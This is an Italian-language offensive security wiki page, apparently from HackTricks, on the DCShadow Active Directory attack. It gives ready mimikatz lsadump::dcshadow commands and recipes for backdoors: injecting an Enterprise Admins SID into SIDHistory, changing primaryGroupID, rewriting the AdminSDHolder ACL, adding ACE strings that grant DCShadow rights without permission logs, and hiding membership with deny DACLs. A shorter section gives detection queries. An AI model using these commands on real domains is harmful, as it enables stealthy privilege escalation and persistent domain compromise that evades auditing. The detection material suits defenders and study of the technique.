# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Registra un **nuovo controller di dominio** in AD e lo utilizza per **inviare attributi** (SIDHistory, SPN...) agli oggetti specificati, **senza** lasciare alcun **log** relativo alle **modifiche**. Sono necessari privilegi da **DA** e bisogna trovarsi nel **dominio radice**.\
Tieni presente che, se usi dati errati, compariranno log davvero brutti.<sup>[[2]](#references)</sup>

Per eseguire l'attacco servono 2 istanze di mimikatz. Una avvierà i server RPC con privilegi SYSTEM (qui devi indicare le modifiche che vuoi apportare), mentre l'altra istanza verrà usata per inviare i valori:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Nota che **`elevate::token`** non funzionerà nella sessione di `mimikatz1`, perché eleva i privilegi del thread, mentre noi dobbiamo elevare il **privilegio del processo**.\
Puoi anche selezionare un oggetto "LDAP": `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Puoi applicare le modifiche da un DA o da un utente con queste autorizzazioni minime:

- Nell'**oggetto di dominio**:
  - _DS-Install-Replica_ (Aggiunta/rimozione di repliche nel dominio)
  - _DS-Replication-Manage-Topology_ (Gestione della topologia di replica)
  - _DS-Replication-Synchronize_ (Sincronizzazione della replica)
- Nell'**oggetto Sites** (e nei relativi elementi figlio) del **contenitore Configuration**:
  - _CreaFiglio ed EliminaFiglio_
- Nell'oggetto del **computer registrato come DC**:
  - _WriteProperty_ (non Write)
- Nell'**oggetto di destinazione**:
  - _WriteProperty_ (non Write)

Puoi usare [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) per concedere questi privilegi a un utente senza privilegi (nota che questo lascerà alcuni log). Questo è molto più restrittivo rispetto ad avere privilegi DA.\
Ad esempio: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Questo significa che il nome utente _**student1**_ , quando effettua l'accesso nel computer _**mcorp-student1**_ , dispone delle autorizzazioni DCShadow sull'oggetto _**root1user**_.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Usare DCShadow per creare backdoor

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Abuso del gruppo primario, lacune nell'enumerazione e rilevamento

- `primaryGroupID` è un attributo distinto dall'elenco `member` del gruppo. DCShadow/DSInternals può scriverlo direttamente (ad es., impostando `primaryGroupID=512` per **Domain Admins**) senza l'applicazione dei controlli di LSASS sul computer, ma AD continua a **spostare** l'utente: la modifica del PGID rimuove sempre l'appartenenza al gruppo primario precedente (lo stesso comportamento si applica a qualsiasi gruppo di destinazione), quindi non è possibile mantenere l'appartenenza al vecchio gruppo primario.<sup>[[1]](#references)</sup>
- Gli strumenti predefiniti impediscono di rimuovere un utente dal suo gruppo primario corrente (`ADUC`, `Remove-ADGroupMember`), quindi per modificare il PGID sono in genere necessarie scritture dirette nella directory (DCShadow/`Set-ADDBPrimaryGroup`).
- La segnalazione delle appartenenze è incoerente:
  - **Include** i membri derivati dal gruppo primario: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Esclude** i membri derivati dal gruppo primario: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit quando esamina `member`, `Get-ADUser <user> -Properties memberOf`.
- I controlli ricorsivi possono non rilevare i membri del gruppo primario se **il gruppo primario è a sua volta annidato** (ad es., il PGID dell'utente punta a un gruppo annidato all'interno di Domain Admins); `Get-ADGroupMember -Recursive` o i filtri LDAP ricorsivi non restituiranno l'utente, a meno che la ricorsione non risolva esplicitamente i gruppi primari.
- Trucchi DACL: gli aggressori possono **negare ReadProperty** su `primaryGroupID` nell'utente (o sull'attributo `member` del gruppo per i gruppi non protetti da AdminSDHolder), nascondendo l'appartenenza effettiva alla maggior parte delle query PowerShell; `net group` continuerà comunque a risolvere l'appartenenza. I gruppi protetti da AdminSDHolder reimposteranno tali negazioni.

Esempi di rilevamento/monitoraggio:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Verificare i gruppi con privilegi confrontando l'output di `Get-ADGroupMember` con quello di `Get-ADGroup -Properties member` o con ADSI Edit, per individuare le discrepanze introdotte da `primaryGroupID` o da attributi nascosti.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception - Assegnare autorizzazioni DCShadow usando DCShadow (senza registri delle autorizzazioni modificati)

Dobbiamo aggiungere le seguenti ACE con il SID del nostro utente alla fine:<sup>[[2]](#references)</sup>

- Sull'oggetto del dominio:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Sull'oggetto computer dell'aggressore: `(A;;WP;;;UserSID)`
- Sull'oggetto utente di destinazione: `(A;;WP;;;UserSID)`
- Sull'oggetto Sites nel contenitore Configuration: `(A;CI;CCDC;;;UserSID)`

Per ottenere l'ACE corrente di un oggetto: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

In questo caso è necessario apportare **diverse modifiche**, non una sola. Nella **sessione mimikatz1** (server RPC), usa il parametro **`/stack` con ogni modifica**. Poi devi usare **`/push`** una sola volta per applicare tutte le modifiche accumulate dal server non autorizzato.

[**Ulteriori informazioni su DCShadow su ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [TrustedSec - Avventure sul comportamento, la segnalazione e lo sfruttamento del gruppo primario](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [Analisi di DCShadow su ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
